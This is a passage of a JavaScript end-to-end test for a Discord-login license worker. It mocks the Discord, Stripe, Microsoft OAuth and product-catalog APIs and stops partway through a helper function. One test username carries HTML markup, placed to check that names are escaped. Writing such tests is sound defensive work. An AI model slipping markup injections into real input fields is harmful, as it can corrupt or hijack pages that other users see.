// End-to-end test: runs the worker in wrangler's local runtime (real D1, real WebCrypto)
// against a mock Discord API, then checks the whole "Continue with Discord" flow.
//   npm test
import { spawn, execFile, execFileSync } from "node:child_process";
import { createServer } from "node:http";
import { createHmac } from "node:crypto";
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, rmSync } from "node:fs";
import net from "node:net";
import tls from "node:tls";
import { tmpdir } from "node:os";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";
import assert from "node:assert/strict";
import { INTEREST_SEED, INTEREST_ADDS } from "../src/interest-seed.js";
import { TERMS } from "../src/terms.js";

const root = join(dirname(fileURLToPath(import.meta.url)), "..");
// The Interests seed and the products added to the list once (INTEREST_ADDS, 2026-11-12), as the worker reads them. Their
// names, sets and pictures come from a product lookup, so the tests go by their SKUs and shape, never their names.
const iKey = (it) => it.store + ":" + String(it.sku).trim().toLowerCase();
const SEED_KEYS = [...new Set(INTEREST_SEED.map(iKey))];
const ADDED = INTEREST_ADDS.flatMap((a) => a.items).filter((it, i, all) => all.findIndex((x) => iKey(x) === iKey(it)) === i);
const SEED_NEW = ADDED.filter((it) => !SEED_KEYS.includes(iKey(it)));   // the additions' products the seed doesn't have
const SEED_ALL = [...SEED_KEYS, ...SEED_NEW.map(iKey)];                 // the list until the owner saves one, in its order
const SEED_REV = INTEREST_ADDS.length;                                  // the seed's rev counts the additions in it
const ADD_IDS = INTEREST_ADDS.map((a) => a.id).sort();
const WORKER_PORT = 8791, APPROVAL_PORT = 8795, DISCORD_PORT = 8792, GUILD = "999000111";
let BASE = `http://127.0.0.1:${WORKER_PORT}`;
const tmp = mkdtempSync(join(tmpdir(), "orbit-license-test-"));

// Discord IDs are snowflakes: the top bits are the account's creation time.
const snowflake = (ms) => String((BigInt(ms) - 1420070400000n) << 22n);
const USERS = {
  alice: { id: snowflake(Date.parse("2019-01-01")), username: "alice", guilds: [GUILD] },
  bob:   { id: snowflake(Date.parse("2020-06-01")), username: "bob", guilds: [GUILD] },
  fresh: { id: snowflake(Date.now() - 2 * 86400000), username: "fresh", guilds: [GUILD] },
  outsider: { id: snowflake(Date.parse("2018-01-01")), username: "outsider", guilds: ["123"] },
  gfail: { id: snowflake(Date.parse("2018-02-01")), username: "gfail", guilds: [GUILD], guildsFail: true },
  robot: { id: snowflake(Date.parse("2018-01-01")), username: "robot", guilds: [GUILD], bot: true },
  carol: { id: snowflake(Date.parse("2021-03-01")), username: "carol_x", guilds: [] },
  dave:  { id: snowflake(Date.parse("2021-04-01")), username: "dave", guilds: [] },
  erin:  { id: snowflake(Date.parse("2021-05-01")), username: "erin", guilds: [] },
  frank: { id: snowflake(Date.parse("2021-06-01")), username: "frank", guilds: [] },
  gina:  { id: snowflake(Date.parse("2021-07-01")), username: "gina", guilds: [] },
  hana:  { id: snowflake(Date.parse("2021-08-01")), username: "hana", guilds: [] },
  ivan:  { id: snowflake(Date.parse("2021-09-01")), username: "ivan", guilds: [] },
  owen:  { id: snowflake(Date.parse("2021-10-01")), username: "owen", guilds: [] },
  quinn: { id: snowflake(Date.parse("2021-11-01")), username: "quinn", guilds: [] },
  rosa:  { id: snowflake(Date.parse("2021-12-01")), username: "rosa", guilds: [] },
  // Payments: buyers approved after payments began.
  tess:  { id: snowflake(Date.parse("2022-01-01")), username: "tess", guilds: [] },
  uma:   { id: snowflake(Date.parse("2022-02-01")), username: "uma", guilds: [] },
  wes:   { id: snowflake(Date.parse("2022-03-01")), username: "wes", guilds: [] },
  xia:   { id: snowflake(Date.parse("2022-05-01")), username: "xia", guilds: [] },   // with the monthly plan no longer offered
  vic:   { id: snowflake(Date.parse("2022-04-01")), username: "vic", guilds: [] },   // approved before payments began
  yuri:  { id: snowflake(Date.parse("2022-06-01")), username: "yuri", guilds: [] },   // inbox access with Submit (page 1.9.147)
  zoe:   { id: snowflake(Date.parse("2022-07-01")), username: "zoe", guilds: [] },    // Interests sent on their own (page 1.9.155)
  cora:  { id: snowflake(Date.parse("2022-07-15")), username: "cora", guilds: [] },
  ned:   { id: snowflake(Date.parse("2022-07-20")), username: "ned.sample_x", guilds: [] },   // a Discord name with a dot and an underscore (2026-12-12)   // Costco's logins with their inbox access (2026-11-19)
  mia:   { id: snowflake(Date.parse("2022-07-25")), username: "mia", guilds: [] },    // the owner's master list (2026-12-12)
  // New users reading the Terms of Service first (2026-11-17), with approval on.
  kim:   { id: snowflake(Date.parse("2022-08-01")), username: "kim", guilds: [] },    // accepts
  lou:   { id: snowflake(Date.parse("2022-08-02")), username: "lou&<b>\"x\"</b>", guilds: [] },   // declines (a name to escape)
  max:   { id: snowflake(Date.parse("2022-08-03")), username: "max", guilds: [] },    // lets the sign-in expire
  nia:   { id: snowflake(Date.parse("2022-08-04")), username: "nia", guilds: [] },    // from the web version
  pia:   { id: snowflake(Date.parse("2022-08-05")), username: "pia", guilds: [] },    // presses Accept twice at once
  rae:   { id: snowflake(Date.parse("2022-08-06")), username: "rae", guilds: [] },    // two sign-ins, denied between them
  sol:   { id: snowflake(Date.parse("2022-08-07")), username: "sol", guilds: [] },    // two sign-ins, key turned off between them
  tia:   { id: snowflake(Date.parse("2022-08-08")), username: "tia", guilds: [] },    // from the web version, approval off
};
const OWNER = snowflake(Date.parse("2017-02-01"));   // NOTIFY_USER_ID in approval mode

const mirrorHits = [];   // requests the worker made for /mirror
const MIRROR_UPDATE = { version: "1.9.99", url: "index-1.9.99.html", sha256: "ab".repeat(32), signature: "c2ln", notes: "Sample" };
const MIRROR_PAGE = "<!doctype html><title>FAFO 1.9.99</title><script>window.x = 1</script>\n";
// Product pictures (app 1.9.113): a stand-in catalog. Ten filler groups newer than the Mega Evolution base set (ME01) push
// it, Prismatic Evolutions and the Scarlet & Violet base set out of the newest ten, so they're only searched for sharing a
// word (or a series) with the name; 905 is newest and answers 500.
const catalogHits = [], imageHits = [];
let catalogDown = false;
const PIXEL = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==", "base64");
const card = (productId, name, number) => ({ productId, name, cleanName: name, imageUrl: "", extendedData: [{ name: "Number", displayName: "Card Number", value: number }, { name: "Rarity", displayName: "Rarity", value: "Double Rare" }] });
const sealed = (productId, name) => ({ productId, name, cleanName: name.replace(/[^\w ]/g, ""), imageUrl: `https://tcgplayer-cdn.tcgplayer.com/product/${productId}_200w.jpg`, extendedData: [] });
const CATALOG_GROUPS = [
  { groupId: 900, name: "ME03: Delta Reign", abbreviation: "ME03", isSupplemental: false, publishedOn: "2026-09-26T00:00:00", modifiedOn: "2026-10-10T00:00:00", categoryId: 3 },
  { groupId: 901, name: "30th Celebration", abbreviation: "30TH", isSupplemental: false, publishedOn: "2026-10-03T00:00:00", modifiedOn: "2026-10-10T00:00:00", categoryId: 3 },
  { groupId: 902, name: "SV: Prismatic Evolutions", abbreviation: "PRE", isSupplemental: false, publishedOn: "2025-01-17T00:00:00", modifiedOn: "2026-10-01T00:00:00", categoryId: 3 },
  { groupId: 903, name: "ME01: Mega Evolution", abbreviation: "MEG", isSupplemental: false, publishedOn: "2025-09-26T00:00:00", modifiedOn: "2026-10-01T00:00:00", categoryId: 3 },
  { groupId: 904, name: "Celebrations", abbreviation: "CEL", isSupplemental: false, publishedOn: "2021-10-08T00:00:00", modifiedOn: "2026-01-01T00:00:00", categoryId: 3 },
  { groupId: 905, name: "ME04: Broken Set", abbreviation: "ME04", isSupplemental: false, publishedOn: "2026-11-20T00:00:00", modifiedOn: "2026-10-10T00:00:00", categoryId: 3 },
  { groupId: 906, name: "SV01: Scarlet & Violet Base Set", abbreviation: "SV01", isSupplemental: false, publishedOn: "2023-03-31T00:00:00", modifiedOn: "2026-01-01T00:00:00", categoryId: 3 },
  ...Array.from({ length: 10 }, (_, i) => ({ groupId: 910 + i, name: `Filler Set ${i + 1}`, abbreviation: "F" + i, isSupplemental: false, publishedOn: `2025-1${i % 3}-1${i}T00:00:00`.replace(/^2025-12-1[3-9]/, "2026-01-1" + i), modifiedOn: "2026-01-01T00:00:00", categoryId: 3 })),
];
const CATALOG_PRODUCTS = {
  900: [sealed(712104, "Delta Reign Pokemon Center Elite Trainer Box"), sealed(712100, "Delta Reign Elite Trainer Box"), sealed(712101, "Delta Reign Booster Box"),
    sealed(712102, "Delta Reign Booster Box Case"), sealed(712103, "Delta Reign Booster Bundle"), sealed(712105, "Delta Reign 3 Pack Blister [Mega Gengar]"),
    sealed(712106, "Delta Reign 3 Pack Blister [Mega Froslass]"), sealed(712190, "30th Celebration Collection"), card(712200, "Mega Gengar ex - 091/131", "091/131")],
  901: [sealed(720001, "30th Celebration Figure Collection [Mew]"), sealed(720003, "30th Celebration Ultra Premium Collection [Day]"),
    sealed(720004, "30th Celebration Ultra Premium Collection [Night]"), sealed(720005, "30th Celebration Ditto Premium Collection"), sealed(720190, "Delta Reign Collection")],
  902: [sealed(600001, "Prismatic Evolutions Elite Trainer Box"), sealed(600002, "Prismatic Evolutions Pokemon Center Elite Trainer Box")],
  903: [sealed(650001, "Mega Evolution Elite Trainer Box [Mega Lucario]"), sealed(650002, "Mega Evolution Elite Trainer Box [Mega Gardevoir]"),
    sealed(650003, "Mega Evolution Booster Bundle")],
  906: [sealed(500001, "Scarlet & Violet Booster Bundle"), sealed(500002, "Scarlet & Violet Elite Trainer Box [Koraidon]")],
  904: [sealed(300001, "Celebrations Elite Trainer Box")],
};
// Stripe's API (2026-09-30.endive), as much of it as the worker uses, kept in memory. Tests change its objects directly (a
// session paid, a subscription past due) and send the webhooks Stripe would. stripeCalls records each request.
const stripeCalls = [], stripeFails = [];   // stripeFails: the next calls whose path matches answer {status, error}
const sx = { n: 0, customers: new Map(), products: new Map(), prices: new Map(), sessions: new Map(), subs: new Map(), invoices: new Map(), refunds: [], intents: new Map(), idem: new Map(),
  declineNext: false, pendingNext: false };
const sxId = (p) => `${p}_${String(++sx.n).padStart(6, "0")}`;
const sxNow = () => Math.floor(Date.now() / 1000);
function stripeRoute(req, u, body) {
  const p = req.method === "GET" || req.method === "DELETE" ? u.searchParams : new URLSearchParams(body), path = u.pathname.slice("/stripe".length);
  const call = { method: req.method, path, params: Object.fromEntries(p), idem: req.headers["idempotency-key"] || null, version: req.headers["stripe-version"], auth: req.headers.authorization };
  stripeCalls.push(call);
  const err = (status, e) => [status, { error: { type: "invalid_request_error", ...e } }];
  const miss = (what) => err(404, { code: "resource_missing", message: `No such ${what}`, param: "id" });
  const f = stripeFails.findIndex((x) => x.path.test(path) && (!x.method || x.method === req.method));
  if (f >= 0) { const x = stripeFails.splice(f, 1)[0]; return [x.status, { error: x.error }]; }
  if (call.idem && sx.idem.has(call.idem)) return sx.idem.get(call.idem);
  const keep = (r) => { if (call.idem) sx.idem.set(call.idem, r); return r; };
  const metadata = (pre) => Object.fromEntries([...p].filter(([k]) => k.startsWith(pre + "[")).map(([k, v]) => [k.slice(pre.length + 1, -1), v]));
  let m;
  if (req.method === "POST" && path === "/v1/customers") {
    const c = { id: sxId("cus"), object: "customer", name: p.get("name"), metadata: metadata("metadata") };
    sx.customers.set(c.id, c); return keep([200, c]);
  }
  if (req.method === "GET" && path === "/v1/prices") {
    const keys = [...p].filter(([k]) => k.startsWith("lookup_keys")).map(([, v]) => v);
    return [200, { object: "list", data: [...sx.prices.values()].filter((x) => keys.includes(x.lookup_key)) }];
  }
  if (req.method === "POST" && path === "/v1/products") {
    if (sx.products.has(p.get("id"))) return err(400, { code: "resource_already_exists", message: "Product already exists." });
    const x = { id: p.get("id"), object: "product", name: p.get("name") }; sx.products.set(x.id, x); return keep([200, x]);
  }
  if (req.method === "POST" && path === "/v1/prices") {
    const x = { id: sxId("price"), object: "price", product: p.get("product"), unit_amount: Number(p.get("unit_amount")), currency: p.get("currency"),
      recurring: { interval: p.get("recurring[interval]") }, lookup_key: p.get("lookup_key") };
    sx.prices.set(x.id, x); return keep([200, x]);
  }
  if (req.method === "POST" && path === "/v1/checkout/sessions") {
    const mode = p.get("mode"), id = sxId("cs_test");
    if (p.get("customer") && !sx.customers.has(p.get("customer"))) return err(400, { code: "resource_missing", param: "customer", message: "No such customer" });
    const items = [];
    for (let i = 0; p.has(`line_items[${i}][quantity]`); i++) items.push({ price: p.get(`line_items[${i}][price]`), quantity: Number(p.get(`line_items[${i}][quantity]`)),
      unit: Number(p.get(`line_items[${i}][price_data][unit_amount]`)) || (sx.prices.get(p.get(`line_items[${i}][price]`)) || {}).unit_amount || 0 });
    const s = { id, object: "checkout.session", url: `https://checkout.stripe.test/c/pay/${id}`, status: "open", payment_status: "unpaid", mode, customer: p.get("customer"),
      client_reference_id: p.get("client_reference_id"), metadata: metadata("metadata"), amount_total: items.reduce((n, x) => n + x.unit * x.quantity, 0), currency: "usd",
      expires_at: Number(p.get("expires_at")), livemode: true, payment_intent: null, subscription: null, success_url: p.get("success_url"), items,
      intent_metadata: metadata("payment_intent_data[metadata]"), sub_metadata: metadata("subscription_data[metadata]") };
    sx.sessions.set(id, s); return keep([200, s]);
  }
  if ((m = /^\/v1\/checkout\/sessions\/([^/]+)(\/expire)?$/.exec(path))) {
    const s = sx.sessions.get(m[1]);
    if (!s) return miss("checkout.session");
    if (!m[2]) return [200, s];
    if (s.status !== "open") return err(400, { message: 'Only Checkout Sessions with a status in ["open"] can be expired.' });
    Object.assign(s, { status: "expired", url: null }); return [200, s];
  }
  if (req.method === "GET" && path === "/v1/subscriptions") {
    if (!sx.customers.has(p.get("customer"))) return err(404, { code: "resource_missing", param: "customer", message: "No such customer" });
    return [200, { object: "list", data: [...sx.subs.values()].filter((x) => x.customer === p.get("customer")) }];
  }
  if ((m = /^\/v1\/subscriptions\/([^/]+)$/.exec(path))) {
    const s = sx.subs.get(m[1]);
    if (!s) return miss("subscription");
    if (req.method === "GET" && p.get("expand[0]") === "latest_invoice") return [200, { ...s, latest_invoice: sx.invoices.get(s.latest_invoice) || null }];
    if (req.method === "DELETE") { Object.assign(s, { status: "canceled", ended_at: sxNow() }); return [200, s]; }
    if (req.method === "POST") {
      if (p.has("cancel_at_period_end")) s.cancel_at_period_end = p.get("cancel_at_period_end") === "true";
      if (p.has("pause_collection[behavior]")) s.pause_collection = { behavior: p.get("pause_collection[behavior]") };
      else if (p.has("pause_collection")) s.pause_collection = null;
      if (p.has("items[0][deleted]")) s.items.data = s.items.data.filter((i) => i.id !== p.get("items[0][id]"));
      else if (p.has("items[0][price]")) {
        if (sx.declineNext) { sx.declineNext = false; return [402, { error: { type: "card_error", code: "card_declined", message: "Your card was declined." } }]; }
        const inv = { id: sxId("in"), object: "invoice", status: "open", hosted_invoice_url: `https://invoice.stripe.test/i/${sx.n}`, created: sxNow(), subscription: s.id };
        sx.invoices.set(inv.id, inv); s.latest_invoice = inv.id;
        if (sx.pendingNext) { sx.pendingNext = false; s.pending_update = { subscription_items: [{ price: p.get("items[0][price]") }] }; return [200, s]; }
        inv.status = "paid";
        s.items.data.push({ id: sxId("si"), object: "subscription_item", price: sx.prices.get(p.get("items[0][price]")), quantity: Number(p.get("items[0][quantity]")), current_period_end: s.items.data[0].current_period_end });
      }
      return [200, s];
    }
    return [200, s];
  }
  if (req.method === "GET" && path === "/v1/invoices") return [200, { object: "list", data: [...sx.invoices.values()].filter((x) => x.subscription === p.get("subscription") && x.status === p.get("status")) }];
  if ((m = /^\/v1\/invoices\/([^/]+)$/.exec(path))) return sx.invoices.has(m[1]) ? [200, sx.invoices.get(m[1])] : miss("invoice");
  if (req.method === "GET" && path === "/v1/refunds") return [200, { object: "list", data: sx.refunds.filter((x) => x.payment_intent === p.get("payment_intent")) }];
  if (req.method === "POST" && path === "/v1/refunds") {
    const r = { id: sxId("re"), object: "refund", amount: Number(p.get("amount")), payment_intent: p.get("payment_intent"), metadata: metadata("metadata"), status: "succeeded", created: sxNow() };
    sx.refunds.push(r); return keep([200, r]);
  }
  if ((m = /^\/v1\/payment_intents\/([^/]+)$/.exec(path))) return sx.intents.has(m[1]) ? [200, sx.intents.get(m[1])] : miss("payment_intent");
  return miss("route " + path);
}
// The buyer finishes on Stripe: a payment session paid (with its PaymentIntent), or a subscription session's plan made.
const sxPay = (id) => {
  const s = sx.sessions.get(id), pi = sxId("pi");
  sx.intents.set(pi, { id: pi, object: "payment_intent", metadata: s.intent_metadata, customer: s.customer });
  return Object.assign(s, { status: "complete", payment_status: "paid", payment_intent: pi });
};
const sxSub = (customer, priceIds, metadata, extra = {}) => {
  const end = sxNow() + 30 * 86400, id = sxId("sub"), inv = { id: sxId("in"), object: "invoice", status: "paid", hosted_invoice_url: `https://invoice.stripe.test/i/${sx.n}`, created: sxNow(), subscription: id };
  sx.invoices.set(inv.id, inv);
  const sub = { id, object: "subscription", status: "active", customer, metadata, cancel_at_period_end: false, pause_collection: null, start_date: sxNow(), ended_at: null,
    latest_invoice: inv.id, pending_update: null, items: { object: "list", data: priceIds.map((id) => ({ id: sxId("si"), object: "subscription_item", price: sx.prices.get(id), quantity: 1, current_period_end: end })) }, ...extra };
  sx.subs.set(sub.id, sub); return sub;
};
// Stripe renews a subscription: the next period, with its invoice a draft for about an hour before it's charged.
const sxRenew = (sub, days = 30) => {
  const inv = { id: sxId("in"), object: "invoice", status: "draft", hosted_invoice_url: `https://invoice.stripe.test/i/${sx.n}`, created: sxNow(), subscription: sub.id };
  sx.invoices.set(inv.id, inv); sub.latest_invoice = inv.id;
  sub.items.data.forEach((i) => { i.current_period_end = sxNow() + days * 86400; });
  return inv;
};
const sxSubscribe = (id) => {
  const s = sx.sessions.get(id), sub = sxSub(s.customer, s.items.map((x) => x.price), s.sub_metadata);
  Object.assign(s, { status: "complete", payment_status: "paid", subscription: sub.id });
  return sub;
};
const webhookPosts = [], webhookEdits = [], webhookFail = [];
const tokenCalls = [];   // the codes the worker exchanged with Discord (the terms page loaded again never does)
const buyerHookPosts = [];   // posts to buyers' own webhooks (order alerts, and Target drawing wins)
let buyerHookDown = false;   // a buyer's webhook whose path has /flaky/ answers 500 (Target drawing wins, page 1.9.167)
let buyerHookHold = null;   // {held, until}: the next post to a buyer's webhook calls held(), then waits for until before answering
let webhookHang = null;   // {ms, code}: the next webhook post waits ms, then fails with code (if given)
let ghDown = false;   // /gh-flaky.json can't be read
// A pretend Microsoft identity token endpoint for Outlook OAuth (1.9.178): the inbox worker's MS_TOKEN_URL points here, and
// it trades a refresh token for an access token for IMAP XOAUTH2. Sample, made-up values only — never a real token.
const MS_REFRESH_OK = "M.sample-refresh-token-ok-not-real";
const MS_ACCESS_OK = "sample-outlook-access-token-not-real";
const msTokenCalls = [];
// Connect Outlook account (device code flow, 1.9.178): a pretend device-code endpoint. start returns a device code; polling
// it is pending once, then mints a refresh token. Sample, made-up values only. Separate arrays so the refresh-token tests'
// msTokenCalls stay clean.
const MS_DEVICE_CODE_OK = "sample-device-code-ok-not-real";
const MS_DEVICE_REFRESH = "M.sample-device-refresh-not-real";
const MS_FAFO_CLIENT_ID = "11111111-1111-1111-1111-111111111111";   // the inbox worker's MS_CLIENT_ID in these tests
const msDeviceCalls = [];       // device-code start calls
const msDevicePolls = {};       // device_code -> how many times it was polled
const discord = createServer(async (req, res) => {
  const chunks = []; for await (const c of req) chunks.push(c);
  const raw = Buffer.concat(chunks), body = raw.toString();
  const send = (code, data) => { res.writeHead(code, { "content-type": "application/json" }); res.end(JSON.stringify(data)); };
  const who = (req.headers.authorization || "").replace("Bearer tok-", "");
  if (req.method === "POST" && req.url === "/oauth2/token") {
    const p = new URLSearchParams(body);
    tokenCalls.push(p.get("code"));
    if (p.get("client_secret") !== "test-secret" || p.get("redirect_uri") !== BASE + "/discord/callback") return send(401, { error: "invalid_client" });
    return USERS[p.get("code")] ? send(200, { access_token: "tok-" + p.get("code"), token_type: "Bearer" }) : send(400, { error: "invalid_grant" });
  }
  if (req.url === "/users/@me" && USERS[who]) { const u = USERS[who]; return send(200, { id: u.id, username: u.username, bot: !!u.bot }); }
  if (req.url === "/users/@me/guilds" && USERS[who]) return USERS[who].guildsFail ? send(500, { message: "down" }) : send(200, USERS[who].guilds.map((id) => ({ id })));
  const u = new URL(req.url, "http://x");
  if (req.method === "GET" && u.pathname === "/gh.json") return send(200, ghList);
  // The same list for one worker, which can be made unreadable (GitHub rate-limiting: a 429 that isn't JSON).
  if (req.method === "GET" && u.pathname === "/gh-flaky.json") {
    if (ghDown) { res.writeHead(429, { "content-type": "text/plain" }); return res.end("Too Many Requests"); }
    return send(200, ghList);
  }
  // GitHub's raw files, for the copy at /mirror (app 1.9.83+).
  if (u.pathname.startsWith("/mirror-src/")) {
    mirrorHits.push(req.url);
    const name = u.pathname.slice("/mirror-src/".length);
    if (name === "update.json") return send(200, MIRROR_UPDATE);
    if (name === "licenses.json") return send(200, ghList);
    if (name === "index-1.9.99.html") { res.writeHead(200, { "content-type": "text/plain" }); return res.end(MIRROR_PAGE); }
    if (name === "index-9.9.9.html") return send(500, { message: "GitHub had a moment" });
    return send(404, {});
  }
  // TCGplayer's catalog as tcgcsv.com publishes it, and its picture servers (product pictures, app 1.9.113).
  if (u.pathname.startsWith("/catalog/")) {
    catalogHits.push(u.pathname);
    if (catalogDown) return send(503, { message: "down" });
    const rest = u.pathname.slice("/catalog/".length);
    if (rest === "groups") return send(200, { totalItems: CATALOG_GROUPS.length, success: true, errors: [], results: CATALOG_GROUPS });
    const m = /^(\d+)\/products$/.exec(rest);
    if (m && m[1] === "905") return send(500, { message: "broken" });
    if (m) { const results = CATALOG_PRODUCTS[m[1]] || []; return send(200, { totalItems: results.length, success: true, errors: [], results }); }
    return send(404, {});
  }
  if (u.pathname.startsWith("/img/")) {
    imageHits.push(u.pathname);
    const [, kind, file] = u.pathname.split("/").slice(1);
    const id = Number((file || "").replace(/_200w\.jpg$|\.jpg$/, ""));
    if (id === 650002) { res.writeHead(200, { "content-type": "text/html" }); return res.end("<p>not a picture</p>"); }
    if (kind === "fit" && id === 600001) return send(404, {});
    res.writeHead(200, { "content-type": "image/png" }); return res.end(PIXEL);
  }
  if (req.method === "POST" && u.pathname === "/webhook") {
    if (webhookHang) {
      const hang = webhookHang; webhookHang = null;
      await new Promise((r) => setTimeout(r, hang.ms));
      if (hang.code) return send(hang.code, { message: "fail" });
    }
    if (webhookFail.length) {
      const code = webhookFail.shift();   // 0 lets that post through
      if (code) return code === 429 ? send(429, { message: "You are being rate limited.", retry_after: 0.3 }) : send(code, { message: "fail" });
    }
    let data, files = [];
    if (/^multipart\//.test(req.headers["content-type"] || "")) {
      const form = await new Response(raw, { headers: { "content-type": req.headers["content-type"] } }).formData();
      data = JSON.parse(form.get("payload_json"));
      for (const [k, v] of form) if (k.startsWith("files[")) files.push({ name: v.name, text: await v.text(), type: v.type });
    } else data = JSON.parse(body);
    const m = { id: "msg" + (webhookPosts.length + 1), wait: u.searchParams.get("wait"), files, ...data };
    webhookPosts.push(m); return send(200, { id: m.id });
  }
  if (req.method === "PATCH" && u.pathname.startsWith("/webhook/messages/")) {
    webhookEdits.push({ id: u.pathname.split("/").pop(), ...JSON.parse(body) }); return send(200, {});
  }
  if (req.method === "POST" && u.pathname.startsWith("/buyerhook/")) {
    if (u.pathname.includes("/dead/")) return send(404, { message: "Unknown Webhook" });
    if (buyerHookDown && u.pathname.includes("/flaky/")) return send(500, { message: "down" });
    if (buyerHookHold) { const h = buyerHookHold; buyerHookHold = null; h.held(); await h.until; }
    buyerHookPosts.push({ path: u.pathname, ...JSON.parse(body) }); return send(200, {});
  }
  if (u.pathname.startsWith("/stripe/v1/")) return send(...stripeRoute(req, u, body));
  // Microsoft's token endpoint (Outlook OAuth, 1.9.178): /ms-token/<tenant>, POST form. The good refresh token gets an
  // access token; anything else is an invalid_grant, as an expired or revoked token would be.
  if (req.method === "POST" && u.pathname.startsWith("/ms-token/")) {
    const p = new URLSearchParams(body);
    // Device-code polling (Connect, 1.9.178): pending the first poll of a device code, then mints a refresh token. Kept out
    // of msTokenCalls so the refresh-token tests' assertions on it stay clean.
    if (p.get("grant_type") === "urn:ietf:params:oauth:grant-type:device_code") {
      if (!p.get("client_id")) return send(400, { error: "invalid_request", error_description: "sample: missing client_id" });
      const dc = p.get("device_code") || "";
      msDevicePolls[dc] = (msDevicePolls[dc] || 0) + 1;
      if (dc === "DENY") return send(400, { error: "authorization_declined", error_description: "sample: the user declined" });
      if (dc === "EXPIRE") return send(400, { error: "expired_token", error_description: "sample: the code expired" });
      if (dc !== MS_DEVICE_CODE_OK) return send(400, { error: "expired_token", error_description: "sample: unknown device code" });
      if (msDevicePolls[dc] < 2) return send(400, { error: "authorization_pending", error_description: "sample: still waiting" });
      return send(200, { token_type: "Bearer", scope: p.get("scope"), expires_in: 3600, ext_expires_in: 3600, access_token: MS_ACCESS_OK, refresh_token: MS_DEVICE_REFRESH });
    }
    msTokenCalls.push({ tenant: u.pathname.slice("/ms-token/".length), clientId: p.get("client_id"), hasSecret: p.has("client_secret"),
      refresh: p.get("refresh_token"), scope: p.get("scope"), grant: p.get("grant_type") });
    if (p.get("grant_type") !== "refresh_token" || !p.get("client_id")) return send(400, { error: "invalid_request", error_description: "sample: missing client_id or grant_type" });
    if (p.get("refresh_token") !== MS_REFRESH_OK) return send(400, { error: "invalid_grant", error_description: "AADSTS70000: The provided value for the 'refresh_token' is not valid (sample)." });
    return send(200, { token_type: "Bearer", scope: p.get("scope"), expires_in: 3600, ext_expires_in: 3600, access_token: MS_ACCESS_OK });
  }
  // Microsoft's device-code endpoint (Connect, 1.9.178): /ms-device/<tenant>, POST form -> a device code and user code.
  if (req.method === "POST" && u.pathname.startsWith("/ms-device/")) {
    const p = new URLSearchParams(body);
    msDeviceCalls.push({ tenant: u.pathname.slice("/ms-device/".length), clientId: p.get("client_id"), scope: p.get("scope") });
    if (!p.get("client_id")) return send(400, { error: "invalid_request", error_description: "sample: missing client_id" });
    return send(200, { device_code: MS_DEVICE_CODE_OK, user_code: "ABCD-1234", verification_uri: "https://microsoft.com/devicelogin",
      interval: 1, expires_in: 900, message: "To sign in, use a web browser to open the page https://microsoft.com/devicelogin and enter the code ABCD-1234 to authenticate." });
  }
  send(404, {});
});

const { publicKey, privateKey } = await crypto.subtle.generateKey({ name: "ECDSA", namedCurve: "P-256" }, true, ["sign", "verify"]);
const privJwk = await crypto.subtle.exportKey("jwk", privateKey);
// A key made by hand, on a signed list like licenses.json on GitHub.
const GH_KEY = "PVLT-GHKE-YGHK-EYGH-KEY2";
const ghHash = Array.from(new Uint8Array(await crypto.subtle.digest("SHA-256", new TextEncoder().encode("pvlt:" + GH_KEY.replace(/-/g, "")))), (b) => b.toString(16).padStart(2, "0")).join("");
// Two more for the vault tests, which need licenses of their own.
const VAULT_KEYS = ["PVLT-VAUL-TKEY-AAAA-0001", "PVLT-VAUL-TKEY-AAAA-0002"];
const hashOfKey = async (k) => Array.from(new Uint8Array(await crypto.subtle.digest("SHA-256", new TextEncoder().encode("pvlt:" + k.replace(/-/g, "")))), (b) => b.toString(16).padStart(2, "0")).join("");
const ghBody = JSON.stringify({ v: 1, issued: new Date().toISOString(), keys: [{ h: ghHash }, ...await Promise.all(VAULT_KEYS.map(async (k) => ({ h: await hashOfKey(k) })))] });
const ghList = { body: ghBody, sig: Buffer.from(await crypto.subtle.sign({ name: "ECDSA", hash: "SHA-256" }, privateKey, new TextEncoder().encode(ghBody))).toString("base64") };
const pubJwk = await crypto.subtle.exportKey("jwk", publicKey);
const common = [
  `DISCORD_CLIENT_ID=test-client`,
  `DISCORD_CLIENT_SECRET=test-secret`,
  `LICENSE_SIGNING_KEY=${JSON.stringify({ kty: "EC", crv: "P-256", x: privJwk.x, y: privJwk.y, d: privJwk.d })}`,
  `ADMIN_TOKEN=test-admin-token`,
  `DISCORD_WEBHOOK_URL=http://127.0.0.1:${DISCORD_PORT}/webhook`,
  `DISCORD_API_BASE=http://127.0.0.1:${DISCORD_PORT}`,
  `GH_LICENSE_URL=http://127.0.0.1:${DISCORD_PORT}/gh.json`,
  `MIRROR_BASE=http://127.0.0.1:${DISCORD_PORT}/mirror-src/`,
  `PICTURES_CATALOG=http://127.0.0.1:${DISCORD_PORT}/catalog`,
  `PICTURES_IMAGES=http://127.0.0.1:${DISCORD_PORT}/img/fit/{id}.jpg http://127.0.0.1:${DISCORD_PORT}/img/cdn/{id}_200w.jpg`,
  `PULL_STALE_MS=3000`,
  `ACCOUNT_OFFER_TTL_MS=8000`,
  `ACCOUNTS_LOW_AT=3`,
  `ASSIGNED_LIMIT=10`,
  `ALERT_WEBHOOK_TEST_PREFIX=http://127.0.0.1:${DISCORD_PORT}/buyerhook/`,
  // Target drawing wins' purges on every request, not once an hour, so a test sees what a request's purge took.
  `RAFFLE_PURGE_MS=0`,
  `GH_LICENSE_PUB=${JSON.stringify({ kty: "EC", crv: "P-256", x: pubJwk.x, y: pubJwk.y })}`,
];

const env = { ...process.env, NO_PROXY: "127.0.0.1,localhost", no_proxy: "127.0.0.1,localhost", CI: "1" };
// Run wrangler's JS entry with this Node, so it works the same on Windows (where .bin/wrangler is a shell script).
const wrangler = [join(root, "node_modules", "wrangler", "bin", "wrangler.js")];
const workers = [];
const imapServers = [];   // the pretend IMAP servers of the inbox tests (1.9.149), closed at the end
let workerLog = () => "";   // the running worker's output, shown when a test fails
// Starts a worker with its own empty database, or on an earlier run's database (`db`).
// `vars` override wrangler.toml's [vars].
async function startWorker(name, port, vars, db) {
  const dir = join(tmp, db || name);
  if (!db) execFileSync(process.execPath, [...wrangler, "d1", "execute", "orbit-license", "--local", "--persist-to", dir, "--file", "schema.sql"], { cwd: root, env, stdio: "pipe" });
  writeFileSync(join(tmp, name + ".env"), [...common, ...vars].join("\n"));
